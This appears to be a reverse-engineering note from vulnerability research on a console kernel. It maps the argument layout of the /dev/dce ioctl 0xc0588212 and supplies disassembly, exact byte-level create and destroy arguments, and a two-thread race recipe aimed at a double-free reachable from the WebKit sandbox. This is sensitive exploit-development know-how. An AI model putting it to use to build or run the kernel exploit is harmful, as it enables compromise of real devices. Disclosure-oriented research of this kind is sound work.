# Finding 6 — /dev/dce EOP ioctl (0xc0588212) argument layout

2026-12-02 · Static RE for the 14.00 first-kernel-read bootstrap (Sony HackerOne, read-only).
Addresses are **unslid link addresses** (base `0xffffffff80210000`). Verified with capstone 5.x
against `14.22/kernel.elf` and `13.60/kernel.elf` only. Short `0x808a...` form = `0xffffffff808a...`.

## CONCLUSION (first)

- **ioctl**: `0xc0588212` decodes as `_IOWR`, **param len 0x58**, group `0x82`, num `0x12`
  (dir bits = 3 = IN|OUT). The sys_ioctl framework copies the full 0x58-byte user buffer into a
  kernel stack buffer before the handler, and copies 0x58 bytes back out after. The handler never
  does its own copyin/copyout of the arg; it operates on the already-copied kernel buffer (`rsi`).
- **Dispatcher (dce `d_ioctl`)**: `0x808a1cf0` (14.22) — signature `(dev, cmd, data, fflag, td)`.
  For `cmd==0xc0588212` it calls the combined create/destroy/query handler
  `0x808a0ee0(rdi=softc, rsi=arg)` with **no cred/authid gate** (sibling ioctls `0xc0188213`,
  `0x40d08214`, `0x9ce88211` do call the `0x80811680` cred check at `td+0x140`; `0xc0588212` does not).
- **Only TWO arg fields are read on input** for both create and destroy:
  - `arg+0x00` dword = **opcode**: `0`=create, `1`=destroy, `2`=query. Anything else → EINVAL (0x16).
  - `arg+0x04` dword = **flags/id word** `F`. Gate: `F & 0x3000` must be non-zero or EINVAL.
    Object id = `bextr(F, start=8, len=6)` = `(F >> 8) & 0x3F`.
- **id constraint (new, must-honor):** because the 6-bit id occupies `F` bits 8..13 and the gate
  tests bits 12,13 (`0x3000`), a valid id must have bit 0x10 or 0x20 set ⇒ **id ∈ [0x10, 0x3F]**
  (16..63). ids 0x00..0x0F are rejected by the gate. Pick any id in [0x10,0x3F] for the race.
- **No other input field matters.** Size (`0x170`), GPU VA and DMAP ptr are all kernel-chosen inside
  `dce_alloc_eop`; the caller supplies none of them. So a minimal create/destroy needs only `arg+0x00`
  and `arg+0x04` set.
- **_IOWR out-direction:** on create success the handler writes back `arg+0x08 = GPU VA`
  (`entry+0x18`) and `arg+0x10 = 0x170` (`entry+0x28`); query (cmd 2) writes back `arg+0x08..+0x20`.
  Destroy writes nothing back. The other arg bytes echo the input on copyout.
- **Pre-zeroing:** NOT required for the kernel to accept the ioctl (unread bytes are ignored), but
  recommended for determinism since +0x08/+0x10 are clobbered on create-success copyout.
- **13.60 vs 14.22:** the arg parse + opcode/id selection + object layout are **byte-identical**;
  only call targets (malloc/bzero/dce_alloc_eop) differ. Safe to rely on for 14.00.

---

## 1. Byte-level map of the 0x58-byte ioctl arg

| off | size | meaning | read by create | read by destroy | required value |
|----|----|----|----|----|----|
| 0x00 | 4 | **opcode**: 0=create, 1=destroy, 2=query | yes | yes | 0 (create) / 1 (destroy) |
| 0x04 | 4 | **flags/id word `F`** | yes | yes | `F & 0x3000 != 0`; id=`(F>>8)&0x3F` ∈ [0x10,0x3F] |
| 0x08 | 8 | **OUT**: GPU VA (=`entry+0x18`) on create-success; zeroed/filled by query | no (written) | no | caller-chosen (ignored on input; clobbered on out) |
| 0x10 | 8 | **OUT**: size `0x170` (=`entry+0x28`) on create-success; filled by query | no (written) | no | ignored on input; clobbered on out |
| 0x18 | 8 | (query OUT only) | no | no | ignored for create/destroy |
| 0x20 | 8 | (query OUT only) | no | no | ignored for create/destroy |
| 0x28..0x57 | 0x30 | unused by handler | no | no | caller-chosen / ignored (echoed on out) |

Field `F` bit layout (dword at arg+0x04):

```
bit:  31 .............. 14 13 12 11 10  9  8  7 .. 0
                          \__________________/
                           id = bits 8..13 (6 bits)
gate: (F & 0x3000) != 0  -> requires id bit 0x10 or 0x20 set -> id >= 0x10
```

## 2. Minimal valid args (0x58 bytes, little-endian) — race on id=0x10

Choose id = 0x10 (any value 0x10..0x3F works; must match between the two threads).
`F = id << 8 = 0x1000` (sets gate bit 0x1000).

**CREATE arg** (opcode 0):
```
offset 0x00: 00 00 00 00            ; opcode = 0 (create)
offset 0x04: 00 10 00 00            ; F = 0x00001000  (id=0x10, gate ok)
offset 0x08..0x57: 00 ...           ; zero (0x08/0x10 are OUT; rest ignored)
```
Raw first 8 bytes: `00 00 00 00 00 10 00 00`, then 0x50 zero bytes.

**DESTROY arg** (opcode 1, same id):
```
offset 0x00: 01 00 00 00            ; opcode = 1 (destroy)
offset 0x04: 00 10 00 00            ; F = 0x00001000  (id=0x10)
offset 0x08..0x57: 00 ...           ; zero
```
Raw first 8 bytes: `01 00 00 00 00 10 00 00`, then 0x50 zero bytes.

Two threads sharing one `/dev/dce` fd issue `ioctl(fd, 0xc0588212, &create_arg)` and
`ioctl(fd, 0xc0588212, &destroy_arg)` concurrently in a loop to race create(0x10) vs destroy(0x10).

## 3. Key instructions (both kernels)

### Parse prologue — BYTE-IDENTICAL in both (only branch displacements differ)
14.22 `0x808a0eee` / 13.60 `0x808a49fe`:
```
8b4e04            mov  ecx, [rsi+4]      ; F = arg+0x04
f7c100300000      test ecx, 0x3000       ; gate: bits 12/13 -> else EINVAL
ba08060000        mov  edx, 0x608
c4e268f7d9        bextr ebx, ecx, edx    ; id = (F>>8)&0x3F   (start=8,len=6)
8b0e              mov  ecx, [rsi]        ; opcode = arg+0x00
83f902            cmp  ecx, 2            ; ==2 -> query
83f901            cmp  ecx, 1            ; ==1 -> destroy
85c9 / jne        test ecx,ecx           ; !=0 -> EINVAL ; ==0 -> create
```
The opcode bytes `8b4e04`, `f7c100300000`, `ba08060000`, `c4e268f7d9`, `8b0e`, `83f902`,
`83f901`, `85c9` are identical in both ELFs.

### Create (opcode 0): malloc/bzero, publish, post-unlock init
14.22 `0x808a0f2b`.. / 13.60 `0x808a4a3b`..:
```
edi=0x840 -> malloc (14.22 0x80e1c6e0 / 13.60 0x80e00970) ; bzero 0x840 (0x80460c20 / 0x80468ff0)
edi=0x18  -> malloc sub-object, store at [entry+0x830]; bzero 0x18; [sub+0x00]=0x40
[entry+0x08] = r14 (softc back-ptr)
spin_lock (14.22 0x808a13b0)
  walk [softc+0x68] list; if [e+0x10]==id -> dup -> free both, return 0x10
  [entry+0x10] = id (ebx)
  [entry+0x838] = [softc+0x68]; [softc+0x68] = entry      ; publish
spin_unlock (14.22 0x808a13d0)
[entry+0x28] = 0x170                                        ; AFTER unlock (race window opens here)
dce_alloc_eop([softc+0x18], &entry+0x18, &entry+0x20, 0x170) ; writes GPU VA, DMAP ptr (can sleep)
on success: [arg+0x08] = [entry+0x18] (GPU VA); [arg+0x10] = [entry+0x28] (0x170)  ; _IOWR out
```

### Destroy (opcode 1): lookup by id, unlink, free both
14.22 `0x808a1072` → match at `0x808a111d` → unlink → `0x808a12eb`:
```
spin_lock; walk [softc+0x68] for [e+0x10]==id; unlink (pred->0x838 = e->0x838); spin_unlock
dce_free_eop([[e+0x08]+0x18], [e+0x18], [e+0x28])          ; 14.22 0x80a74740
free([e+0x830], 0x18) ; free(e, 0x840)                     ; 14.22 0x80e1c6f0
```
Destroy reads NO arg field other than opcode(+0x00) and id(+0x04); it matches and frees by id.

### Query (opcode 2) — for completeness, not used by the race
14.22 `0x808a10a8`: lookup by id; if sub-object `[sub+4]==[sub+8]` returns zeros in arg+0x08..+0x20,
else copies a 0x20-byte table row (`base+idx*0x20 +0x30..+0x48`) into arg+0x08..+0x20. Read-back only.

## 4. Still needs on-console confirmation
- Full `open("/dev/dce")` (not just `stat`) succeeds from the WebKit sandbox (handler is ungated statically).
- Winning the create/destroy race on retail and steering it to the double-free (vs the NULL-deref
  panic when `dce_alloc_eop` fails after the entry was already unlinked).
- The id range [0x10,0x3F] gives 48 usable slots; whether the 32-slot `dce_alloc_eop` pool
  (error 0xc on exhaustion) interacts with id choice should be observed live.
- These are text-RVA-independent: the arg layout + opcode/id parsing are the firmware-stable facts
  the PoC relies on; no 14.00 RVA is needed to build well-formed create/destroy args.
